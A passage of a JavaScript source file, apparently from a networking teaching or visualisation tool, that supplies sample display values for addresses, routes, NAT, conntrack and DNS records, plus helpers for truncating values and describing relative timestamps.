      out.value = item.value || '192.0.2.10/24\nnetwork 192.0.2.0 · broadcast 192.0.2.255';
      break;
    case 'ipv6addr':
      out.value = item.value || '2001:db8:1::10/64\nnetwork 2001:db8:1:: · last 2001:db8:1:0:ffff:ffff:ffff:ffff';
      break;
    case 'packet':
      out.value = item.value || 'IPv4 192.0.2.10 -> 198.51.100.20\nTCP 51514 -> 443 · TTL 64 · DF';
      break;
    case 'route':
      out.value = item.value || '10.1.2.0/24 via 192.0.2.1 dev eth0\nlongest-prefix match · metric 100';
      break;
    case 'arp':
      out.value = item.value || '192.0.2.1 -> aa:bb:cc:dd:ee:01\nstate REACHABLE · dev eth0';
      break;
    case 'natrule':
      out.value = item.value || 'snat 10.0.0.0/24 to 203.0.113.5\nsnat · postrouting · oifname wan0';
      break;
    case 'conntrack':
      out.value = item.value || 'tcp 10.0.0.10:51514 -> 203.0.113.5:62001\npeer 198.51.100.20:443 · ESTABLISHED';
      break;
    case 'subnet':
      out.value = item.value || '10.20.4.0/22\nhosts 10.20.4.1 - 10.20.7.254 · 1022 usable';
      break;
    case 'nd':
      out.value = item.value || '2001:db8:1::1 -> aa:bb:cc:dd:ee:01\nstate REACHABLE · dev eth0';
      break;
    case 'ra':
      out.value = item.value || 'RA from fe80::1\nprefix 2001:db8:1::/64 · A=1 L=1 · lifetime 1800s';
      break;
    case 'dnsrecord':
      out.value = item.value || 'app.example.com. 300 IN A 192.0.2.20\napp.example.com. 300 IN AAAA 2001:db8:2::20';
      break;
    default:
      out.value = String(item.value ?? pseudo(seed, 32));
  }
  return out;
}

/** Short, readable preview of a token value. */
export function preview(value, max = 18) {
  if (!value) return '';
  const s = String(value);
  if (s.length <= max) return s;
  return s.slice(0, max - 1) + '…';
}

/** Human description of a unixtime claim relative to now. */
export function relTime(ts) {
  if (typeof ts !== 'number') return '';
  const diff = ts - now();
  const abs = Math.abs(diff);
  const unit = abs < 120 ? `${abs}s` : abs < 7200 ? `${Math.round(abs / 60)} min` : abs < 172800 ? `${Math.round(abs / 3600)} h` : `${Math.round(abs / 86400)} d`;
  return diff >= 0 ? `in ${unit}` : `${unit} ago`;
}
